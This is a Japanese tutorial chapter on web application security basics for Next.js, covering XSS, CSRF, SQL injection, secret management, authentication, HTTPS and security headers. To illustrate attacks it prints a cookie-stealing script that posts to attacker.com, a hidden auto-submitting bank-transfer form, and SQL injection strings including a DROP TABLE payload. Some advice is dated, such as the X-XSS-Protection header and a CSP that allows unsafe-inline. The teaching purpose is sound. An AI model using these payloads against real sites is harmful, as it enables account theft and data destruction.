# 第14章: セキュリティ基礎

## 学習目標

この章では、Webアプリケーションのセキュリティ基礎を学び、安全なサイトを構築するための知識を習得します。

- なぜセキュリティが重要なのかを深く理解する
- よくある脆弱性（XSS・CSRF・SQL Injection等）を理解する
- 認証と認可の違いを理解する
- セキュアなコーディング習慣を身につける
- HTTPS と暗号化の重要性を理解する
- セキュリティヘッダーの設定方法を学ぶ

---

## 0. なぜセキュリティが重要なのか

### 0-1. セキュリティ侵害の恐ろしさ

**現実に起きている被害**:

```
【個人情報漏洩】
2022年: 大手企業から 500万件の個人情報流出
→ 賠償金: 数十億円、信頼失墜、株価暴落

【アカウント乗っ取り】
あなたのWebサイトが狙われる
→ ユーザーのパスワードが盗まれる
→ 他のサイトでも同じパスワードを使っていたら...
→ 銀行口座やSNSまで乗っ取られる

【サイト改ざん】
ハッカーがサイトの内容を書き換える
→ 偽の情報が表示される
→ ユーザーの信頼を失う
→ ビジネスが破綻
```

### 0-2. 初心者でもセキュリティは必須

**よくある誤解**:

❌ 「自分のサイトは小さいから狙われない」
- → **ボットが自動で脆弱性を探している**（規模は関係ない）

❌ 「個人情報を扱ってないから大丈夫」
- → **サイト自体が踏み台にされる**（他の攻撃の中継点になる）

❌ 「セキュリティは難しいから後回し」
- → **後から追加するのは非常に困難**（最初から組み込むべき）

### 0-3. セキュリティ侵害のコスト

**金銭的コスト**:

```
【攻撃を受けた場合】
├─ システム復旧費用: 数百万円〜
├─ 調査費用: 数十万円〜
├─ 法的対応: 数百万円〜
├─ 賠償金: 数千万円〜数億円
└─ 信頼回復の広告費: 数百万円〜

【セキュリティ対策をした場合】
├─ 設計段階での対策: ほぼ無料（知識があれば）
├─ セキュリティツール: 月数千円〜
└─ 定期的な監査: 年数万円〜

→ 予防の方が圧倒的に安い！
```

**時間的コスト**:

```
【攻撃を受けた場合】
サービス停止: 数日〜数週間
復旧作業: 24時間体制
信頼回復: 数ヶ月〜数年

【事前対策】
設計時に考慮: +10%の開発時間
セキュリティテスト: 週数時間

→ 予防の方が圧倒的に楽！
```

### 0-4. セキュリティの基本原則

**1. 多層防御（Defense in Depth）**

1つの対策ではなく、複数の対策を重ねる

```
┌─────────────────────┐
│ ユーザー             │
├─────────────────────┤
│ ① HTTPSで通信を暗号化 │
├─────────────────────┤
│ ② 入力値の検証       │
├─────────────────────┤
│ ③ 認証・認可         │
├─────────────────────┤
│ ④ データベース暗号化 │
├─────────────────────┤
│ ⑤ サーバー監視       │
└─────────────────────┘
```

**2. 最小権限の原則（Principle of Least Privilege）**

必要最小限の権限だけを与える

```
❌ 悪い例:
全てのユーザーに管理者権限を付与

✅ 良い例:
一般ユーザー: 読み取りのみ
編集者: 記事の編集のみ
管理者: 全ての操作
```

**3. セキュアバイデフォルト（Secure by Default）**

デフォルトで安全な設定にする

```
❌ 悪い例:
初期パスワード: "admin"（誰でも知っている）

✅ 良い例:
初期パスワード: ランダム生成、初回ログイン時に変更を強制
```

---

## 1. よくある脆弱性

### 1-1. XSS (Cross-Site Scripting)

**何が起こるのか**: 攻撃者がサイトに悪意のあるJavaScriptを埋め込む

**攻撃の例**:

```typescript
// ❌ 危険なコード
function UserComment({ comment }: { comment: string }) {
  // ユーザーの入力をそのまま表示
  return <div dangerouslySetInnerHTML={{ __html: comment }} />;
}

// 攻撃者がコメント欄に入力:
<script>
  // ユーザーのCookieを盗む
  fetch('https://attacker.com/steal?cookie=' + document.cookie);
</script>

// → 他のユーザーがこのコメントを見ると、Cookieが盗まれる！
```

**被害**:

- ユーザーのセッションIDが盗まれる → アカウント乗っ取り
- クレジットカード情報が盗まれる
- サイトが改ざんされる

**対策**:

```typescript
// ✅ 安全なコード（Reactはデフォルトで安全）
function UserComment({ comment }: { comment: string }) {
  // Reactは自動でエスケープしてくれる
  return <div>{comment}</div>;
}

// 攻撃者が "<script>alert('XSS')</script>" と入力しても、
// 実際には "&lt;script&gt;alert('XSS')&lt;/script&gt;" と表示される
// → スクリプトとして実行されない！
```

**dangerouslySetInnerHTML は本当に危険**:

```typescript
// ❌ 絶対にやってはいけない
<div dangerouslySetInnerHTML={{ __html: userInput }} />

// ✅ どうしても必要な場合はサニタイズ
import DOMPurify from 'isomorphic-dompurify';

function SafeHTML({ html }: { html: string }) {
  const cleanHTML = DOMPurify.sanitize(html);
  return <div dangerouslySetInnerHTML={{ __html: cleanHTML }} />;
}
```

### 1-2. CSRF (Cross-Site Request Forgery)

**何が起こるのか**: ユーザーが意図しない操作を実行させられる

**攻撃の例**:

```
1. ユーザーが銀行サイトにログイン（正常）
2. 別タブで悪意のあるサイトを開く
3. 悪意のあるサイトに隠されたフォーム:
   <form action="https://bank.com/transfer" method="POST">
     <input name="to" value="攻撃者の口座" />
     <input name="amount" value="100000" />
   </form>
   <script>document.forms[0].submit()</script>

4. ユーザーの知らない間に送金される！
   （ブラウザは自動でCookieを送信するため）
```

**対策**:

**1. CSRFトークンを使う**

```typescript
// サーバー側でトークン生成
function generateCSRFToken() {
  return crypto.randomBytes(32).toString('hex');
}

// フォームにトークンを埋め込む
<form action="/transfer" method="POST">
  <input type="hidden" name="csrf_token" value={csrfToken} />
  <input name="amount" />
  <button>送金</button>
</form>

// サーバー側でトークンを検証
if (req.body.csrf_token !== req.session.csrf_token) {
  return res.status(403).send('Invalid CSRF token');
}
```

**2. SameSite Cookie を使う**

```typescript
// Next.js の API Route
import { serialize } from 'cookie';

export async function POST(request: Request) {
  const cookie = serialize('session', sessionId, {
    httpOnly: true,
    secure: true,
    sameSite: 'lax', // 他のサイトからのリクエストではCookieを送信しない
    maxAge: 3600,
    path: '/',
  });

  return new Response('OK', {
    headers: { 'Set-Cookie': cookie },
  });
}
```

### 1-3. SQLインジェクション

**何が起こるのか**: データベースに不正なSQLを実行させる

**攻撃の例**:

```typescript
// ❌ 危険なコード（文字列連結）
const userId = req.query.id; // ユーザー入力: "1 OR 1=1"
const query = `SELECT * FROM users WHERE id = ${userId}`;
// 実際のSQL: SELECT * FROM users WHERE id = 1 OR 1=1
// → 全ユーザーの情報が取得される！

// または、削除攻撃
// ユーザー入力: "1; DROP TABLE users; --"
// 実際のSQL: SELECT * FROM users WHERE id = 1; DROP TABLE users; --
// → usersテーブルが削除される！
```

**対策（プレースホルダーを使う）**:

```typescript
// ✅ 安全なコード（プリペアドステートメント）
import { sql } from '@vercel/postgres';

const userId = req.query.id;
const result = await sql`SELECT * FROM users WHERE id = ${userId}`;
// → 自動でエスケープされる（SQLとして実行されない）

// または、ORMを使う
import { prisma } from '@/lib/prisma';

const user = await prisma.user.findUnique({
  where: { id: userId }
});
// → Prisma が自動で安全なクエリを生成
```

**重要**: **絶対に文字列連結でSQLを書かない！**

### 1-4. 認証情報の漏洩

**よくあるミス**:

```typescript
// ❌ 危険: パスワードを平文で保存
const user = {
  email: 'user@example.com',
  password: 'password123' // そのまま保存
};
// → データベースが漏洩したら全員のパスワードがバレる

// ❌ 危険: 環境変数をコミット
// .env ファイルをGitにコミット
DATABASE_PASSWORD=super_secret_password
// → GitHub上に公開される → 攻撃される

// ❌ 危険: APIキーをクライアント側に埋め込む
const API_KEY = 'sk_live_xxxxxx'; // ソースコードに直接書く
fetch(`https://api.example.com/data?key=${API_KEY}`);
// → ブラウザの開発者ツールで見られる → 悪用される
```

**対策**:

```typescript
// ✅ 安全: パスワードをハッシュ化
import bcrypt from 'bcrypt';

const hashedPassword = await bcrypt.hash(password, 10);
const user = {
  email: 'user@example.com',
  password: hashedPassword // ハッシュを保存
};
// → データベースが漏洩してもパスワードは分からない

// ログイン時の検証
const isValid = await bcrypt.compare(inputPassword, user.password);

// ✅ 安全: 環境変数を適切に管理
// .env.local（Gitにコミットしない）
DATABASE_PASSWORD=super_secret_password

// .gitignore に追加
.env.local
.env*.local

// ✅ 安全: APIキーはサーバー側でのみ使う
// app/api/data/route.ts (サーバー側)
export async function GET() {
  const API_KEY = process.env.API_KEY; // サーバー側でのみアクセス可能
  const data = await fetch(`https://api.example.com/data?key=${API_KEY}`);
  return Response.json(data);
}
```

---

## 2. 認証と認可

### 2-1. 認証（Authentication）vs 認可（Authorization）

**認証**: 「あなたは誰ですか？」を確認する

```
例: ログイン
├─ メールアドレス
└─ パスワード
   ↓
「このユーザーは本人だ」と確認
```

**認可**: 「あなたは何ができますか？」を確認する

```
例: ページアクセス
ユーザーA（一般）: 記事閲覧のみ ← 認可
ユーザーB（編集者）: 記事編集可能 ← 認可
ユーザーC（管理者）: 全ての操作可能 ← 認可
```

### 2-2. 安全なパスワードポリシー

**最低限の要件**:

```typescript
function validatePassword(password: string): string[] {
  const errors: string[] = [];

  // 長さチェック
  if (password.length < 12) {
    errors.push('パスワードは12文字以上にしてください');
  }

  // 複雑さチェック
  if (!/[A-Z]/.test(password)) {
    errors.push('大文字を1文字以上含めてください');
  }
  if (!/[a-z]/.test(password)) {
    errors.push('小文字を1文字以上含めてください');
  }
  if (!/[0-9]/.test(password)) {
    errors.push('数字を1文字以上含めてください');
  }
  if (!/[!@#$%^&*]/.test(password)) {
    errors.push('記号を1文字以上含めてください');
  }

  // よくあるパスワードをチェック
  const commonPasswords = ['password', '12345678', 'qwerty'];
  if (commonPasswords.includes(password.toLowerCase())) {
    errors.push('よくあるパスワードは使用できません');
  }

  return errors;
}
```

### 2-3. セッション管理

**セッションとは**: ログイン状態を保持する仕組み

```
1. ユーザーがログイン
   ↓
2. サーバーがセッションIDを生成
   ↓
3. セッションIDをCookieに保存
   ↓
4. 以降のリクエストでセッションIDを送信
   ↓
5. サーバーがセッションIDを確認して、ログイン状態を判定
```

**安全なCookieの設定**:

```typescript
// Next.js API Route
import { serialize } from 'cookie';

export async function POST(request: Request) {
  const sessionId = generateSessionId();

  const cookie = serialize('session', sessionId, {
    httpOnly: true,      // JavaScriptからアクセス不可（XSS対策）
    secure: true,        // HTTPS通信のみ（盗聴対策）
    sameSite: 'lax',     // CSRF対策
    maxAge: 3600,        // 1時間で期限切れ
    path: '/',           // 全てのパスで有効
  });

  return new Response('Login successful', {
    headers: { 'Set-Cookie': cookie },
  });
}
```

### 2-4. JWT (JSON Web Token)

**JWTとは**: サーバーレスな認証方式

```
従来のセッション:
クライアント ←→ サーバー ←→ データベース
                          （セッション情報を保存）

JWT:
クライアント ←→ サーバー
（トークンに全情報が含まれる、DBは不要）
```

**JWTの構造**:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.
eyJ1c2VySWQiOjEyMywibmFtZSI6IueUsOS4rSJ9.
SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c

↓ デコードすると

Header: { "alg": "HS256", "typ": "JWT" }
Payload: { "userId": 123, "name": "田中" }
Signature: （秘密鍵で署名）
```

**Next.js での実装例**:

```typescript
// lib/auth.ts
import { SignJWT, jwtVerify } from 'jose';

const secret = new TextEncoder().encode(process.env.JWT_SECRET);

// トークン生成
export async function createToken(userId: number) {
  const token = await new SignJWT({ userId })
    .setProtectedHeader({ alg: 'HS256' })
    .setExpirationTime('1h') // 1時間で期限切れ
    .sign(secret);

  return token;
}

// トークン検証
export async function verifyToken(token: string) {
  try {
    const { payload } = await jwtVerify(token, secret);
    return payload;
  } catch (error) {
    return null; // トークンが無効
  }
}

// Middleware で保護
// middleware.ts
import { NextResponse } from 'next/server';
import type { NextRequest } from 'next/server';
import { verifyToken } from '@/lib/auth';

export async function middleware(request: NextRequest) {
  const token = request.cookies.get('token')?.value;

  if (!token) {
    return NextResponse.redirect(new URL('/login', request.url));
  }

  const payload = await verifyToken(token);
  if (!payload) {
    return NextResponse.redirect(new URL('/login', request.url));
  }

  return NextResponse.next();
}

export const config = {
  matcher: '/dashboard/:path*', // /dashboard 以下を保護
};
```

---

## 3. HTTPS と暗号化

### 3-1. なぜHTTPSが必要なのか

**HTTP（暗号化なし）の問題**:

```
【HTTPの通信】
あなた → 「パスワード: abc123」 → サーバー
         ↑
    盗聴者が見れる！（平文で送信）

例: カフェの公衆Wi-Fi
→ 同じネットワークの誰でも通信内容を見られる
→ パスワード、クレジットカード番号が盗まれる
```

**HTTPS（暗号化あり）の安全性**:

```
【HTTPSの通信】
あなた → 「#$%^&*!@#」（暗号化） → サーバー
         ↑
    盗聴者が見ても解読できない！

→ 公衆Wi-Fiでも安全
```

### 3-2. Vercel は自動でHTTPS

**嬉しいニュース**: Next.js を Vercel にデプロイすると、**自動でHTTPS化されます！**

```bash
# デプロイするだけ
git push origin main

# Vercel が自動で:
# ✅ SSL証明書を発行
# ✅ HTTPSを有効化
# ✅ HTTPをHTTPSにリダイレクト
```

**確認方法**:

```
https://your-site.vercel.app
         ↑
      鍵マークが表示されればOK
```

### 3-3. Mixed Content の回避

**Mixed Content**: HTTPSページの中にHTTPコンテンツがある状態（危険）

```typescript
// ❌ 危険: HTTPSページでHTTP画像を読み込む
<img src="http://example.com/photo.jpg" />
// → ブラウザがブロックする or 警告を表示

// ✅ 安全: HTTPSで読み込む
<img src="https://example.com/photo.jpg" />

// ✅ さらに良い: プロトコル相対URL
<img src="//example.com/photo.jpg" />
// → 自動でHTTPSになる
```

---

## 4. セキュリティヘッダー

### 4-1. なぜヘッダーが重要なのか

**HTTPヘッダー**: ブラウザに「このサイトはこういうセキュリティ設定だよ」と伝える

```
サーバー → ブラウザ
「このサイトは iframe に埋め込まないで」
「JavaScriptは同じドメインからのみ実行して」
「全ての通信をHTTPSで行って」

→ ブラウザが自動で保護してくれる
```

### 4-2. 重要なセキュリティヘッダー

**Next.js で設定する**:

```javascript
// next.config.js
module.exports = {
  async headers() {
    return [
      {
        source: '/:path*',
        headers: [
          // 1. XSS対策
          {
            key: 'X-XSS-Protection',
            value: '1; mode=block',
          },
          // 2. クリックジャッキング対策
          {
            key: 'X-Frame-Options',
            value: 'DENY', // iframeに埋め込ませない
          },
          // 3. MIMEタイプスニッフィング対策
          {
            key: 'X-Content-Type-Options',
            value: 'nosniff',
          },
          // 4. HTTPS強制
          {
            key: 'Strict-Transport-Security',
            value: 'max-age=31536000; includeSubDomains', // 1年間HTTPSを強制
          },
          // 5. リファラーポリシー
          {
            key: 'Referrer-Policy',
            value: 'strict-origin-when-cross-origin',
          },
          // 6. Permissions Policy（旧 Feature-Policy）
          {
            key: 'Permissions-Policy',
            value: 'camera=(), microphone=(), geolocation=()', // カメラ等へのアクセスを制限
          },
        ],
      },
    ];
  },
};
```

### 4-3. Content Security Policy (CSP)

**CSP**: 「どこからスクリプトを読み込んで良いか」を制限する強力なヘッダー

```javascript
// next.config.js
module.exports = {
  async headers() {
    return [
      {
        source: '/:path*',
        headers: [
          {
            key: 'Content-Security-Policy',
            value: [
              "default-src 'self'", // デフォルトは同じドメインのみ
              "script-src 'self' 'unsafe-inline' 'unsafe-eval'", // スクリプトの読み込み元
              "style-src 'self' 'unsafe-inline'", // CSSの読み込み元
              "img-src 'self' data: https:", // 画像の読み込み元
              "font-src 'self' data:",
              "connect-src 'self' https://api.example.com", // APIの接続先
            ].join('; '),
          },
        ],
      },
    ];
  },
};
```

**CSPの効果**:

```typescript
// 攻撃者が悪意のあるスクリプトを注入しようとする
<script src="https://evil.com/steal.js"></script>

// CSPがブロック！
// Console: "Refused to load the script 'https://evil.com/steal.js'
//          because it violates the Content Security Policy."

→ XSS攻撃を大幅に軽減できる
```

---

## 5. 入力値の検証（バリデーション）

### 5-1. クライアント側とサーバー側の両方で検証

**重要な原則**: 「クライアント側の検証は信用しない」

```
❌ 悪い例:
クライアント側でのみ検証
→ ブラウザの開発者ツールで簡単に回避される
→ 攻撃者は直接APIを叩く

✅ 良い例:
クライアント側: UXのため（即座にエラー表示）
サーバー側: セキュリティのため（必ず検証）
```

**実装例**:

```typescript
// components/ContactForm.tsx（クライアント側）
'use client';

import { useState } from 'react';

export default function ContactForm() {
  const [email, setEmail] = useState('');
  const [message, setMessage] = useState('');
  const [error, setError] = useState('');

  // クライアント側の検証（UXのため）
  const validateEmail = (email: string) => {
    const regex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    return regex.test(email);
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setError('');

    // クライアント側検証
    if (!validateEmail(email)) {
      setError('メールアドレスの形式が正しくありません');
      return;
    }

    if (message.length < 10) {
      setError('メッセージは10文字以上入力してください');
      return;
    }

    // サーバーに送信
    const response = await fetch('/api/contact', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ email, message }),
    });

    if (!response.ok) {
      const data = await response.json();
      setError(data.error);
    }
  };

  return (
    <form onSubmit={handleSubmit}>
      <input
        type="email"
        value={email}
        onChange={(e) => setEmail(e.target.value)}
        required
      />
      <textarea
        value={message}
        onChange={(e) => setMessage(e.target.value)}
        required
      />
      {error && <p style={{ color: 'red' }}>{error}</p>}
      <button type="submit">送信</button>
    </form>
  );
}
```

```typescript
// app/api/contact/route.ts（サーバー側）
import { NextResponse } from 'next/server';

// サーバー側の検証（セキュリティのため）必ず行う！
function validateInput(email: string, message: string) {
  const errors: string[] = [];

  // メールアドレス検証
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  if (!emailRegex.test(email)) {
    errors.push('メールアドレスの形式が正しくありません');
  }

  // メッセージ検証
  if (message.length < 10) {
    errors.push('メッセージは10文字以上入力してください');
  }

  if (message.length > 1000) {
    errors.push('メッセージは1000文字以内にしてください');
  }

  // HTMLタグの検出（XSS対策）
  if (/<script|<iframe|javascript:/i.test(message)) {
    errors.push('不正な入力が検出されました');
  }

  return errors;
}

export async function POST(request: Request) {
  const { email, message } = await request.json();

  // サーバー側検証
  const errors = validateInput(email, message);
  if (errors.length > 0) {
    return NextResponse.json(
      { error: errors.join(', ') },
      { status: 400 }
    );
  }

  // ここでデータベースに保存、メール送信など

  return NextResponse.json({ success: true });
}
```

### 5-2. バリデーションライブラリを使う

**Zod を使った型安全なバリデーション**:

```bash
npm install zod
```

```typescript
// lib/validations.ts
import { z } from 'zod';

export const contactSchema = z.object({
  email: z
    .string()
    .min(1, 'メールアドレスを入力してください')
    .email('メールアドレスの形式が正しくありません'),
  message: z
    .string()
    .min(10, 'メッセージは10文字以上入力してください')
    .max(1000, 'メッセージは1000文字以内にしてください'),
});

export type ContactFormData = z.infer<typeof contactSchema>;
```

```typescript
// app/api/contact/route.ts
import { NextResponse } from 'next/server';
import { contactSchema } from '@/lib/validations';

export async function POST(request: Request) {
  const body = await request.json();

  // Zodで検証
  const result = contactSchema.safeParse(body);

  if (!result.success) {
    // バリデーションエラー
    return NextResponse.json(
      { error: result.error.errors[0].message },
      { status: 400 }
    );
  }

  // 検証済みのデータ（型安全）
  const { email, message } = result.data;

  // 処理を続ける...

  return NextResponse.json({ success: true });
}
```

---

## 6. セキュアなコーディング習慣

### 6-1. 秘密情報をコードに含めない

```typescript
// ❌ 絶対にやってはいけない
const API_KEY = 'sk_live_12345abcde'; // ハードコード
const DATABASE_URL = 'postgresql://user:password@localhost/db';

// ✅ 環境変数を使う
// .env.local
API_KEY=sk_live_12345abcde
DATABASE_URL=postgresql://user:password@localhost/db

// コード内
const API_KEY = process.env.API_KEY;
```

**`.gitignore` に追加**:

```
.env.local
.env*.local
.env.production.local
```

### 6-2. エラーメッセージは慎重に

```typescript
// ❌ 危険: 詳細すぎるエラーメッセージ
try {
  await db.query('SELECT * FROM users WHERE email = ?', [email]);
} catch (error) {
  return NextResponse.json({
    error: `Database error: ${error.message}`
    // → データベースの構造が漏れる
  });
}

// ✅ 安全: 一般的なエラーメッセージ
try {
  await db.query('SELECT * FROM users WHERE email = ?', [email]);
} catch (error) {
  console.error('Database error:', error); // サーバーログに記録
  return NextResponse.json({
    error: '処理中にエラーが発生しました' // ユーザーには一般的なメッセージ
  }, { status: 500 });
}
```

### 6-3. レート制限（Rate Limiting）

**なぜ必要？**: ブルートフォース攻撃（総当たり攻撃）を防ぐ

```
攻撃者: ログインを1秒間に1000回試行
→ パスワードを総当たりで破る

レート制限あり:
「1分間に5回まで」に制限
→ 攻撃が実質不可能に
```

**実装例（簡易版）**:

```typescript
// lib/rateLimit.ts
const rateLimit = new Map<string, { count: number; resetTime: number }>();

export function checkRateLimit(
  identifier: string, // IPアドレスやユーザーID
  limit: number = 5,   // 制限回数
  windowMs: number = 60000 // 1分間
): boolean {
  const now = Date.now();
  const record = rateLimit.get(identifier);

  if (!record || now > record.resetTime) {
    // 新規 or 時間経過でリセット
    rateLimit.set(identifier, {
      count: 1,
      resetTime: now + windowMs,
    });
    return true;
  }

  if (record.count >= limit) {
    // 制限超過
    return false;
  }

  // カウント増加
  record.count++;
  return true;
}

// 使い方
// app/api/login/route.ts
export async function POST(request: Request) {
  const ip = request.headers.get('x-forwarded-for') || 'unknown';

  if (!checkRateLimit(ip, 5, 60000)) {
    return NextResponse.json(
      { error: 'ログイン試行回数が多すぎます。1分後に再試行してください' },
      { status: 429 }
    );
  }

  // ログイン処理...
}
```

### 6-4. 依存関係の監査

**なぜ必要？**: npm パッケージに脆弱性が見つかることがある

```bash
# 脆弱性をチェック
npm audit

# 自動で修正
npm audit fix

# 定期的に依存関係を更新
npm update
```

**Dependabot を有効化**（GitHubの機能）:

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule:
      interval: "weekly"
    open-pull-requests-limit: 10
```

---

## 7. セキュリティチェックリスト

### 7-1. 開発時

- [ ] 環境変数を `.env.local` で管理（`.gitignore` に追加済み）
- [ ] パスワードをハッシュ化して保存（bcrypt等を使用）
- [ ] ユーザー入力を必ずサーバー側で検証
- [ ] SQLインジェクション対策（プリペアドステートメント使用）
- [ ] XSS対策（`dangerouslySetInnerHTML` を避ける）
- [ ] CSRF対策（トークンまたは SameSite Cookie）

### 7-2. デプロイ時

- [ ] HTTPSが有効（Vercelは自動）
- [ ] セキュリティヘッダーを設定
- [ ] CSPを設定
- [ ] エラーメッセージは一般的な内容に
- [ ] 本番用の強力な秘密鍵を使用
- [ ] 不要なファイルを公開しない（`.env`、`node_modules`等）

### 7-3. 運用時

- [ ] 定期的に `npm audit` を実行
- [ ] ログを監視（不審なアクセスを検出）
- [ ] バックアップを定期的に取得
- [ ] 脆弱性情報をチェック
- [ ] 依存関係を最新に保つ

---

## まとめ

この章では、Webセキュリティの基礎を学びました。

**重要なポイント**:

1. **セキュリティは後回しにできない**: 最初から組み込むべき
2. **多層防御**: 1つの対策ではなく、複数の対策を重ねる
3. **よくある脆弱性を理解**: XSS、CSRF、SQLインジェクション
4. **ユーザー入力は信用しない**: 必ずサーバー側で検証
5. **秘密情報の管理**: 環境変数を使い、Gitにコミットしない
6. **HTTPSは必須**: Vercelは自動で対応
7. **セキュリティヘッダー**: ブラウザの保護機能を活用
8. **継続的な監視**: 定期的にチェック・更新する

**セキュリティは「完璧」ではなく「継続的改善」**: 新しい脆弱性は常に発見されます。学び続け、アップデートし続けることが重要です。

## この章で習得すべきスキル

学習を完了したら、以下の項目をチェックしてください:

### 基礎知識の理解
- [ ] なぜセキュリティが重要なのかを説明できる
- [ ] セキュリティ侵害の具体的な被害を理解している
- [ ] 多層防御の概念を理解している
- [ ] 最小権限の原則を理解している
- [ ] セキュアバイデフォルトの考え方を理解している

### よくある脆弱性
- [ ] XSS（クロスサイトスクリプティング）を説明できる
- [ ] CSRF（クロスサイトリクエストフォージェリ）を説明できる
- [ ] SQLインジェクションを説明できる
- [ ] それぞれの脆弱性の対策方法を知っている
- [ ] `dangerouslySetInnerHTML` の危険性を理解している

### 認証と認可
- [ ] 認証と認可の違いを説明できる
- [ ] 安全なパスワードポリシーを設計できる
- [ ] パスワードのハッシュ化を実装できる（bcrypt等）
- [ ] セッション管理の仕組みを理解している
- [ ] JWTの基本的な仕組みを理解している
- [ ] 安全なCookie設定（httpOnly, secure, sameSite）を理解している

### HTTPS と暗号化
- [ ] なぜHTTPSが必要なのかを説明できる
- [ ] Vercelが自動でHTTPSを設定してくれることを知っている
- [ ] Mixed Content の問題を理解している
- [ ] HTTPとHTTPSの違いを説明できる

### セキュリティヘッダー
- [ ] セキュリティヘッダーの役割を理解している
- [ ] X-Frame-Options を設定できる
- [ ] Strict-Transport-Security を理解している
- [ ] Content-Security-Policy (CSP) の基本を理解している
- [ ] Next.js でセキュリティヘッダーを設定できる

### 入力値検証
- [ ] クライアント側とサーバー側の両方で検証すべき理由を理解している
- [ ] サーバー側の検証を必ず実装できる
- [ ] Zodなどのバリデーションライブラリを使える
- [ ] SQLインジェクション対策（プリペアドステートメント）を実装できる

### セキュアなコーディング
- [ ] 環境変数を適切に管理できる
- [ ] `.env.local` を `.gitignore` に追加している
- [ ] 秘密情報をコードにハードコードしない
- [ ] エラーメッセージを適切に制御できる
- [ ] レート制限の必要性を理解している

### 実践スキル
- [ ] 安全なログインフォームを実装できる
- [ ] XSS攻撃を防ぐコードを書ける
- [ ] CSRF対策を実装できる
- [ ] セキュリティヘッダーを設定できる
- [ ] `npm audit` でパッケージの脆弱性をチェックできる

### 運用とメンテナンス
- [ ] 依存関係を定期的に更新する重要性を理解している
- [ ] セキュリティチェックリストを活用できる
- [ ] セキュリティは継続的改善であることを理解している

## 参考リンク

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [MDN Web Security](https://developer.mozilla.org/ja/docs/Web/Security)
- [Next.js Security Headers](https://nextjs.org/docs/app/building-your-application/configuring/content-security-policy)
- [JWT.io](https://jwt.io/)
- [npm audit documentation](https://docs.npmjs.com/cli/v8/commands/npm-audit)
